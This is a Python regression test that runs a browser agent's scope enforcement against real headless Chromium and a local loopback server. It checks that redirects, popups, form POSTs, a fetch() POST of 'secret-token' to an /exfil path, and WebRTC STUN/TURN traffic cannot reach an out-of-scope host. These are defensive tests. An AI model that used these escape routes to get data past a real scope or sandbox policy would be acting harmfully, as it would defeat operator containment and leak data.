#!/usr/bin/env python3
"""
Real-Chromium regression test for F-4038 (round 2 + round 3).

test_browser_agent_scope.py proves the *code path* exists but drives a
FakePage that updates `page.url` synchronously inside click()/evaluate()/
keyboard.press() — that is not how a real browser behaves, and the PR's
first round was blocked on exactly that gap:

  - evaluate_js running `window.location = 'https://evil...'` returns
    before the navigation commits in real Playwright, so a check made
    right after `page.evaluate()` returns still sees the old, in-scope
    URL. The out-of-scope navigation completes anyway.
  - A delayed redirect (setTimeout) after an in-scope click fires after
    the one-off post-action check already ran and passed.
  - A post-hoc check only reverts (`go_back()`) after the out-of-scope
    request (a GET, or a form POST with its body/cookies) already left
    the browser.
  - `target=_blank` popups are a different Page object; the post-hoc
    check on `self._page.url` never looks at them.

Round 2 fixed those by aborting out-of-scope *top-level navigation
requests* at the network layer via `ctx.route()`, which this test proved
by driving a real headless Chromium instance against an in-memory
`route.fulfill()` fixture (no real network needed).

Round 3 fixes what that round-2 fixture couldn't exercise: a route
handler only sees the *first* URL of a navigation — it is never
re-invoked for an HTTP redirect hop — so an in-scope URL that 302s to an
out-of-scope host (an open redirect) sailed straight through, and
evaluate_js could still `fetch()`/`sendBeacon()`/`Image().src` an
out-of-scope host directly, since only top-level navigations were
checked. Proving either of those requires a *real* HTTP redirect
response, which `route.fulfill()` can't produce from nothing — so this
version serves every page from a real local `ThreadingHTTPServer` on
loopback (reusing the pattern from the adversary's round-2 proof:
`127.0.0.1` is the in-scope host, `localhost` is the out-of-scope host,
both routed to the very same server process over loopback, so no real
network access is used or needed).

This test drives the real `BrowserExecutor` against a real headless
Chromium instance and asserts, for each scenario, that the out-of-scope
*request* itself never reaches the server — not just that the visible
page URL gets reverted afterwards.

Run with: python3 -m pytest test_browser_agent_scope_realbrowser.py -q
      or: python3 test_browser_agent_scope_realbrowser.py
"""

import socket
import sys
import threading
import unittest
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path

import browser_agent
from playwright.async_api import async_playwright

IN_SCOPE_HOST = "127.0.0.1"
OUT_OF_SCOPE_HOST = "localhost"


def _pages(port: int) -> dict:
    inp = f"{IN_SCOPE_HOST}:{port}"
    out = f"{OUT_OF_SCOPE_HOST}:{port}"
    return {
        "/start": (200, "text/html", f"""
            <html><body>
              <a id="evil" href="http://{out}/steal">leave scope</a>
              <a id="ok" href="http://{inp}/next">stay in scope</a>
              <a id="blank" href="http://{out}/popup" target="_blank">popup leave scope</a>
              <a id="slow" href="http://{inp}/slow">direct delayed redirect</a>
              <a id="redir" href="http://{inp}/redir">in-scope open redirect</a>
              <a id="late" href="http://{inp}/late">delayed redirect via in-scope redirector</a>
              <form id="f" action="http://{out}/submit" method="post">
                <input id="q" name="q">
              </form>
            </body></html>
        """),
        "/next": (200, "text/html", "<html><body>next page</body></html>"),
        "/slow": (200, "text/html", f"""
            <html><body>slow page
              <script>
                setTimeout(function() {{ location.href = 'http://{out}/late2'; }}, 300);
              </script>
            </body></html>
        """),
        # An in-scope URL that open-redirects to an out-of-scope host.
        "/redir": (302, None, "", f"http://{out}/evil"),
        # A page that waits, then navigates to the in-scope /redir above —
        # exercising the "delayed redirect through an in-scope redirector"
        # case the adversary proved against round 2.
        "/late": (200, "text/html", f"""
            <html><body>late page
              <script>
                setTimeout(function() {{ location.href = 'http://{inp}/redir'; }}, 300);
              </script>
            </body></html>
        """),
        "/evil": (200, "text/html", "<html><body>OFFSCOPE</body></html>"),
        "/steal": (200, "text/html", "<html><body>OFFSCOPE</body></html>"),
        "/popup": (200, "text/html", "<html><body>OFFSCOPE</body></html>"),
        "/submit": (200, "text/html", "<html><body>OFFSCOPE submitted</body></html>"),
        "/exfil": (200, "text/plain", "received"),
        # --- round 4: an in-scope 302 must not corrupt page.url/relative
        # links, in-scope WebSockets must still work, and an aborted
        # out-of-scope sub-resource must not make the *next* in-scope
        # action look like a blocked navigation.
        "/login": (302, None, "", f"http://{inp}/app/home"),
        "/app/home": (200, "text/html", """
            <html><body>home<a id="rel" href="settings">settings</a></body></html>
        """),
        "/settings": (200, "text/html", "<html><body>settings page</body></html>"),
        "/thirdparty": (200, "text/html", f"""
            <html><body>has a third-party image
              <img src="http://{out}/analytics.png">
              <a id="tpok" href="http://{inp}/tpnext">still in scope</a>
            </body></html>
        """),
        "/tpnext": (200, "text/html", "<html><body>tp next page</body></html>"),
        "/analytics.png": (200, "image/png", b"\x89PNG\r\n"),
        "/ws": (101, None, "", None),
    }


class _Server:
    """A real local HTTP server on loopback serving `_pages`, logging every
    request it actually receives (by Host header) so a test can assert an
    out-of-scope request never reached it."""

    def __init__(self):
        self.requests_seen: list[str] = []
        self.lock = threading.Lock()
        pages = {}

        class Handler(BaseHTTPRequestHandler):
            def log_message(self, *a):
                pass

            def _record(self):
                with outer.lock:
                    outer.requests_seen.append(f"http://{self.headers.get('Host')}{self.path}")

            def do_GET(self):
                self._record()
                entry = pages.get(self.path)
                if entry is None:
                    self.send_response(404)
                    self.end_headers()
                    return
                status, ctype, body = entry[0], entry[1], entry[2]
                self.send_response(status)
                if ctype:
                    self.send_header("Content-Type", ctype)
                if status in (301, 302, 303, 307, 308):
                    self.send_header("Location", entry[3])
                self.end_headers()
                if isinstance(body, str):
                    body = body.encode()
                self.wfile.write(body)

            def do_POST(self):
                self._record()
                length = int(self.headers.get("Content-Length", 0))
                self.rfile.read(length)
                entry = pages.get(self.path, (200, "text/plain", "ok"))
                self.send_response(entry[0])
                if entry[1]:
                    self.send_header("Content-Type", entry[1])
                self.end_headers()
                body = entry[2]
                if isinstance(body, str):
                    body = body.encode()
                self.wfile.write(body)

        outer = self
        self._handler_cls = Handler
        self.httpd = ThreadingHTTPServer(("127.0.0.1", 0), Handler)
        self.port = self.httpd.server_address[1]
        self.httpd.pages = pages
        pages.update(_pages(self.port))
        self.thread = threading.Thread(target=self.httpd.serve_forever, daemon=True)
        self.thread.start()

    def url(self, host: str, path: str) -> str:
        return f"http://{host}:{self.port}{path}"

    def any_request_reached(self, host: str) -> bool:
        with self.lock:
            return any(host in u for u in self.requests_seen)

    def clear(self):
        with self.lock:
            self.requests_seen.clear()

    def stop(self):
        self.httpd.shutdown()
        self.httpd.server_close()


class RealBrowserScopeTest(unittest.IsolatedAsyncioTestCase):
    async def asyncSetUp(self):
        self.server = _Server()
        scope = {"in_scope": {"domains": [IN_SCOPE_HOST]}}
        self.executor = browser_agent.BrowserExecutor(scope, Path("/tmp/F-4038-realbrowser-output"))
        self.executor.playwright = await async_playwright().start()
        # Launch exactly like `BrowserExecutor.setup()` does — using the
        # production `_chromium_launch_args()` helper itself, so this test
        # can never silently drift from what setup() actually launches
        # with — rather than `executor.setup()` itself, so this test
        # doesn't also recreate the "default" context setup() already
        # creates.
        self.executor.browser = await self.executor.playwright.chromium.launch(
            headless=True,
            args=browser_agent._chromium_launch_args(scope),
        )
        await self.executor._new_context("default")

        await self.executor.execute("navigate", {"url": self.server.url(IN_SCOPE_HOST, "/start")})
        self.server.clear()  # ignore the initial in-scope navigate

    async def asyncTearDown(self):
        await self.executor.teardown()
        self.server.stop()

    def _any_request_reached(self, host: str) -> bool:
        return self.server.any_request_reached(host)

    async def test_click_out_of_scope_link_never_reaches_network(self):
        result = await self.executor.execute("click", {"selector": "#evil"})
        self.assertIn("error", result)
        self.assertFalse(
            self._any_request_reached(OUT_OF_SCOPE_HOST),
            f"out-of-scope request was sent: {self.server.requests_seen}",
        )
        self.assertIn(IN_SCOPE_HOST, self.executor._page.url)

    async def test_evaluate_js_location_assignment_never_reaches_network(self):
        """The item's own example: window.location = <out-of-scope-url>."""
        result = await self.executor.execute(
            "evaluate_js",
            {"code": f"window.location = '{self.server.url(OUT_OF_SCOPE_HOST, '/x')}'"},
        )
        self.assertIn("error", result)
        self.assertFalse(
            self._any_request_reached(OUT_OF_SCOPE_HOST),
            f"out-of-scope request was sent: {self.server.requests_seen}",
        )
        state = await self.executor.execute("get_page_state", {})
        self.assertIn(IN_SCOPE_HOST, state["url"])
        self.assertNotIn(OUT_OF_SCOPE_HOST, state["url"])

    async def test_delayed_redirect_after_in_scope_click_never_reaches_network(self):
        # The click's own target (#slow) is in scope; its page fires a
        # setTimeout redirect straight to the out-of-scope host 300ms
        # later, inside click's own post-action wait.
        await self.executor.execute("click", {"selector": "#slow"})
        await self.executor._page.wait_for_timeout(1200)
        state = await self.executor.execute("get_page_state", {})
        self.assertFalse(
            self._any_request_reached(OUT_OF_SCOPE_HOST),
            f"delayed out-of-scope redirect reached the network: {self.server.requests_seen}",
        )
        self.assertNotIn(OUT_OF_SCOPE_HOST, state["url"])

    async def test_submit_form_out_of_scope_post_never_sent(self):
        await self.executor.execute("fill", {"selector": "#q", "value": "secret-token"})
        await self.executor.execute("submit_form", {})
        self.assertFalse(
            self._any_request_reached(OUT_OF_SCOPE_HOST),
            f"out-of-scope form POST reached the network: {self.server.requests_seen}",
        )

    async def test_target_blank_popup_out_of_scope_never_reaches_network(self):
        result = await self.executor.execute("click", {"selector": "#blank"})
        await self.executor._page.wait_for_timeout(500)
        self.assertFalse(
            self._any_request_reached(OUT_OF_SCOPE_HOST),
            f"out-of-scope popup reached the network: {self.server.requests_seen}",
        )
        self.assertIn(IN_SCOPE_HOST, self.executor._page.url)

    async def test_in_scope_click_is_unaffected(self):
        result = await self.executor.execute("click", {"selector": "#ok"})
        self.assertNotIn("error", result)
        self.assertIn(f"{IN_SCOPE_HOST}", result["url"])
        self.assertIn("/next", result["url"])
        self.assertTrue(self._any_request_reached(IN_SCOPE_HOST))

    async def test_navigate_out_of_scope_still_rejected_before_any_request(self):
        result = await self.executor.execute("navigate", {"url": self.server.url(OUT_OF_SCOPE_HOST, "/")})
        self.assertIn("error", result)
        self.assertEqual(self.server.requests_seen, [])

    # --- round 3: HTTP redirect chains must be checked hop by hop ---

    async def test_navigate_to_in_scope_redirect_never_reaches_out_of_scope(self):
        """navigate to an in-scope URL that itself 302s out of scope must
        not land on, or ever request, the out-of-scope target."""
        result = await self.executor.execute("navigate", {"url": self.server.url(IN_SCOPE_HOST, "/redir")})
        self.assertIn("error", result)
        self.assertFalse(
            self._any_request_reached(OUT_OF_SCOPE_HOST),
            f"redirect target was requested: {self.server.requests_seen}",
        )
        self.assertNotIn(OUT_OF_SCOPE_HOST, self.executor._page.url)

    async def test_click_in_scope_redirect_never_reaches_out_of_scope(self):
        """Clicking an in-scope link whose target 302s out of scope must
        not let the out-of-scope GET reach the network."""
        result = await self.executor.execute("click", {"selector": "#redir"})
        self.assertIn("error", result)
        self.assertFalse(
            self._any_request_reached(OUT_OF_SCOPE_HOST),
            f"redirect target was requested: {self.server.requests_seen}",
        )
        self.assertNotIn(OUT_OF_SCOPE_HOST, self.executor._page.url)

    async def test_late_redirect_via_in_scope_redirector_never_reaches_out_of_scope(self):
        """A delayed JS redirect that lands on an in-scope *redirector*,
        which then 302s out of scope, must still be blocked — the whole
        chain is checked, not just the first hop's literal URL."""
        await self.executor.execute("click", {"selector": "#late"})
        await self.executor._page.wait_for_timeout(1200)
        state = await self.executor.execute("get_page_state", {})
        self.assertFalse(
            self._any_request_reached(OUT_OF_SCOPE_HOST),
            f"redirect target was requested: {self.server.requests_seen}",
        )
        self.assertNotIn(OUT_OF_SCOPE_HOST, state["url"])

    async def test_evaluate_js_fetch_post_to_out_of_scope_blocked(self):
        """evaluate_js must not be able to exfiltrate data to an
        out-of-scope host via a direct fetch(), even though that never
        navigates the tracked page."""
        exfil_url = self.server.url(OUT_OF_SCOPE_HOST, "/exfil")
        result = await self.executor.execute(
            "evaluate_js",
            {"code": (
                f"fetch('{exfil_url}', {{method:'POST', mode:'no-cors', "
                "body:'secret-token'}).then(()=>'sent').catch(e=>'failed:'+e)"
            )},
        )
        await self.executor._page.wait_for_timeout(300)
        self.assertFalse(
            self._any_request_reached(OUT_OF_SCOPE_HOST),
            f"evaluate_js fetch reached the out-of-scope host: {self.server.requests_seen}",
        )
        self.assertNotEqual(result.get("result"), "sent")

    # --- round 4: fixing the escape must not regress legitimate in-scope
    # behaviour (the adversary's round-3 findings against the
    # route.fetch()+route.fulfill() redirect emulation) ---

    async def test_in_scope_redirect_preserves_url_and_relative_links(self):
        """An in-scope 302 (e.g. /login -> /app/home) must leave
        `page.url`/the document base on the *final* URL, not the original
        one, so a relative link on the landed page resolves against the
        right path. The old route.fetch()+route.fulfill() redirect
        emulation committed the final body under the original request's
        URL instead."""
        result = await self.executor.execute("navigate", {"url": self.server.url(IN_SCOPE_HOST, "/login")})
        self.assertNotIn("error", result)
        self.assertIn("/app/home", result["url"])
        resolved = await self.executor._page.evaluate(
            "document.getElementById('rel').href"
        )
        # Relative to the real final URL /app/home, "settings" resolves
        # to the sibling /app/settings. If page.url/the document base had
        # stayed on the pre-redirect /login (the round-3 bug), it would
        # have resolved to the top-level /settings instead.
        self.assertIn("/app/settings", resolved)

    async def test_in_scope_websocket_handshake_reaches_server(self):
        """A WebSocket to an in-scope host must still have its handshake
        sent. Serving in-scope documents via route.fulfill() made
        Chromium never send WebSocket handshakes at all from them — this
        asserts the handshake request itself reaches the server,
        independent of whether this test's minimal handler completes the
        upgrade."""
        self.server.clear()
        ws_url = f"ws://{IN_SCOPE_HOST}:{self.server.port}/ws"
        await self.executor._page.evaluate(f"""
            new Promise((resolve) => {{
                const ws = new WebSocket('{ws_url}');
                ws.onopen = () => resolve('open');
                ws.onerror = () => resolve('error');
                ws.onclose = () => resolve('closed');
                setTimeout(() => resolve('timeout'), 2000);
            }})
        """)
        self.assertTrue(
            self._any_request_reached(f"{IN_SCOPE_HOST}:{self.server.port}/ws"),
            f"in-scope WebSocket handshake never reached the server: {self.server.requests_seen}",
        )

    async def test_blocked_third_party_subresource_does_not_block_next_action(self):
        """An in-scope page that happens to load a blocked, out-of-scope
        sub-resource (analytics/CDN/font) must not make the *next*
        in-scope action — click, fill, submit_form, evaluate_js — look
        like a blocked navigation. The old per-request route handler set
        `blocked_nav` for any aborted request, not just navigations, so
        `_revert_if_out_of_scope` reported the next unrelated action as
        'navigation blocked' and discarded its real result."""
        await self.executor.execute("navigate", {"url": self.server.url(IN_SCOPE_HOST, "/thirdparty")})
        await self.executor._page.wait_for_timeout(500)
        self.assertFalse(
            self._any_request_reached(OUT_OF_SCOPE_HOST),
            "the third-party image must itself still be blocked",
        )
        result = await self.executor.execute("evaluate_js", {"code": "document.title || 'TP'"})
        self.assertNotIn("error", result)
        self.assertEqual(result.get("result"), "TP")
        click_result = await self.executor.execute("click", {"selector": "#tpok"})
        self.assertNotIn("error", click_result)
        self.assertIn("/tpnext", click_result["url"])

    # --- round 5: WebRTC ICE (STUN/TURN) sends UDP straight to a literal
    # IP and never asks the DNS resolver, so the --host-resolver-rules
    # layer alone does not stop evaluate_js from exfiltrating data over
    # WebRTC to an out-of-scope IP/port. ---

    async def test_evaluate_js_webrtc_stun_turn_never_reaches_out_of_scope_ip(self):
        """evaluate_js must not be able to reach an out-of-scope literal IP
        via WebRTC ICE gathering (STUN/TURN), which bypasses DNS entirely
        and so is not covered by --host-resolver-rules (F-4038 round 5
        adversary review). --force-webrtc-ip-handling-policy=
        disable_non_proxied_udp is the layer that must block this."""
        target_host = "127.0.0.2"
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        try:
            sock.bind((target_host, 0))
        except OSError:
            sock.close()
            self.skipTest(f"cannot bind {target_host} on this host")
            return
        target_port = sock.getsockname()[1]

        received: list[tuple[bytes, tuple]] = []
        stop = threading.Event()

        def _drain():
            sock.settimeout(0.2)
            while not stop.is_set():
                try:
                    data, addr = sock.recvfrom(4096)
                    received.append((data, addr))
                except Exception:
                    continue

        drain_thread = threading.Thread(target=_drain, daemon=True)
        drain_thread.start()

        try:
            js = f"""
                new Promise((resolve) => {{
                    const pc = new RTCPeerConnection({{iceServers: [
                        {{urls: 'stun:{target_host}:{target_port}'}},
                        {{urls: 'turn:{target_host}:{target_port}?transport=udp',
                          username: 'u', credential: 'p'}}
                    ]}});
                    pc.createDataChannel('x');
                    pc.onicecandidate = (e) => {{ if (!e.candidate) resolve('done'); }};
                    pc.createOffer().then((o) => pc.setLocalDescription(o));
                    setTimeout(() => resolve('timeout'), 4000);
                }})
            """
            result = await self.executor.execute("evaluate_js", {"code": js})
            self.assertNotIn("error", result)

            await self.executor._page.wait_for_timeout(500)
        finally:
            stop.set()
            drain_thread.join(timeout=2)
            sock.close()

        self.assertEqual(
            len(received), 0,
            f"WebRTC sent {len(received)} UDP datagram(s) to out-of-scope "
            f"{target_host}:{target_port}: {received}",
        )


if __name__ == "__main__":
    sys.exit(unittest.main())
